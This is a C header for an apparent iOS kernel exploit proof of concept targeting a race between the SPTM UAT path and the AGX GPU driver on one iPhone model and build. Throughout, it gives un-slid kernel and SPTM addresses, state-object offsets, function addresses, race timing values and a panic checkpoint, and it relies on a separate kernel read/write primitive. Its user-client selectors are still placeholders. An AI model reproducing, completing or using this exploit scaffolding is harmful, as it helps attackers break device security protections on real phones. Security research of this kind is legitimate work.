/*
 * sptm_poc.h — constants and offsets for the iOS 27.0.1 (24A446, iPhone16,2)
 * SPTM UAT vs AGX RTK cross-domain race PoC.
 *
 * All kernel VAs are un-slid. Add krw_kernel_slide() where noted.
 * SPTM VAs are already absolute in disassembly (base 0xfffffff027000000).
 */

#ifndef SPTM_POC_H
#define SPTM_POC_H

#include <stdint.h>
#include <stdbool.h>

/* ---------------------------------------------------------------- *
 * Target build
 * ---------------------------------------------------------------- */
#define TARGET_BUILD        "24A446"
#define TARGET_PRODUCT      "iPhone16,2"
#define TARGET_BOARD        "D84AP"
#define TARGET_KERNELCACHE_UUID "4060C064-49CF-CA7A-653B-8AE3B2524400"

/* ---------------------------------------------------------------- *
 * Kernel slide (must be filled by Terminus KRW)
 * ---------------------------------------------------------------- */
extern uint64_t g_kernel_slide;

/* ---------------------------------------------------------------- *
 * AGX G16P mode flag (in __DATA.__bss of com.apple.AGXG16P)
 * bit0 = 1  -> IOUAT/SPTM path (removeClientContextID -> ioctl 0xbee1)
 * bit0 = 0  -> AGX-internal UAT path
 * ---------------------------------------------------------------- */
#define OFF_AGX_UAT_MODE_FLAG   0x0b3f5de8ULL

/* ---------------------------------------------------------------- *
 * SPTM UAT state object
 * H = *(uint64_t*)VA_SPTM_STATE_PTR
 * ---------------------------------------------------------------- */
#define VA_SPTM_STATE_PTR       0xfffffff0270921b8ULL

#define H_TTBAT_LOCK            0x60   /* 4-byte atomic lock */
#define H_SLOT_ARRAY            0x78   /* ptr to 16-byte slots */
#define H_ENABLED_BYTE          0x80   /* 1-byte enabled */
#define H_CTX_PTR               0x138  /* ptr to struct containing ctx_id (27.0.1) */
#define H_VERIFY_FLAG           0x1a0  /* 1-byte verify/gmmu flag */
#define H_CTX_ID_OFF            0x18   /* ctx_id offset within *ctx_ptr */

/* Slot layout (16 bytes per slot) */
#define SLOT_SIZE               16
#define SLOT_FLAG_OFF           0x0    /* 1-byte active/flag */
#define SLOT_VALUE_OFF          0x8    /* 8-byte value, bit0 cleared on remove */

/* ---------------------------------------------------------------- *
 * Key function VAs (for reference; not called directly from userland)
 * ---------------------------------------------------------------- *
 * IOUAT:
 *   removeClientContextID  : 0xfffffff00afab72c   (ioctl w1=0xbee1)
 *   setClientContextID     : 0xfffffff00afab5ec
 *   taskDied               : 0xfffffff00afaa538
 *   commitUnmaps           : 0xfffffff00afaa700
 *   UAT_PPL_IOCTL_REMOVE_CONTEXT_ID = 0xbee1
 *
 * AGXG16P:
 *   AGXGartG16::setContextID (vtable+0x80) : 0xfffffff0083b6a4c
 *   AGXGartG16::unmap        (vtable+0x88) : 0xfffffff0083b692c
 *   AGXFirmwareKextRTBuddy::powerStateChange       : 0xfffffff0083132bc
 *   AGXFirmwareKextRTBuddy::powerStateChangeGated  : 0xfffffff0083136cc
 *
 * IOGPUFamily:
 *   IOGPU::terminateQueues : 0xfffffff009d64e5c
 *   (IOGPUDeviceUserClient external method selectors: TODO, enumerate below)
 * ---------------------------------------------------------------- */
#define VA_IOUAT_REMOVE_CLIENT_CTX_ID   0xfffffff00afab72cULL
#define VA_IOUAT_SET_CLIENT_CTX_ID      0xfffffff00afab5ecULL
#define VA_AGX_SET_CONTEXT_ID           0xfffffff0083b6a4cULL
#define VA_AGX_POWER_STATE_CHANGE       0xfffffff0083132bcULL
#define VA_IOGPU_TERMINATE_QUEUES       0xfffffff009d64e5cULL

/* ---------------------------------------------------------------- *
 * IOGPUDeviceUserClient selectors
 * ---------------------------------------------------------------- *
 * TODO(community): these MUST be replaced with the real selector indexes
 * from IOGPUFamily's IOExternalMethodDispatch table. Until then, the PoC
 * will simply fail at IOServiceOpen or IOConnectCallScalarMethod.
 * See README section "Open questions" for how to extract them.
 * ---------------------------------------------------------------- */
#define SEL_NEW_COMMAND_QUEUE           0x0000 /* PLACEHOLDER */
#define SEL_DELETE_COMMAND_QUEUE        0x0001 /* PLACEHOLDER */
#define SEL_CREATE_IO_COMMAND_QUEUE     0x0002 /* PLACEHOLDER */
#define SEL_DESTROY_IO_COMMAND_QUEUE    0x0003 /* PLACEHOLDER */
#define SEL_CREATE_IO_COMMAND_BUFFER    0x0004 /* PLACEHOLDER */
#define SEL_DESTROY_IO_COMMAND_BUFFER   0x0005 /* PLACEHOLDER */

/* ---------------------------------------------------------------- *
 * Timing defaults (to be tuned per device)
 * ---------------------------------------------------------------- */
#define DEFAULT_ITERATIONS              200
#define DEFAULT_OBSERVER_INTERVAL_US    50000    /* 50 ms */
#define DEFAULT_QUEUE_CHURN_US          20000    /* 20 ms between churn ops */
#define DEFAULT_IDLE_DELAY_US           200000   /* 200 ms idle target */
#define DEFAULT_WAKE_WORK_ITERATIONS    8
#define DEFAULT_HARD_TIMEOUT_S          30

/* Panic detection checkpoint */
#define PANIC_CHECKPOINT_MAGIC          0x5350544d52414345ULL  /* "SPTMRACE" */
#define PANIC_CHECKPOINT_PATH           "/var/mobile/Documents/sptm_race.checkpoint"

#endif /* SPTM_POC_H */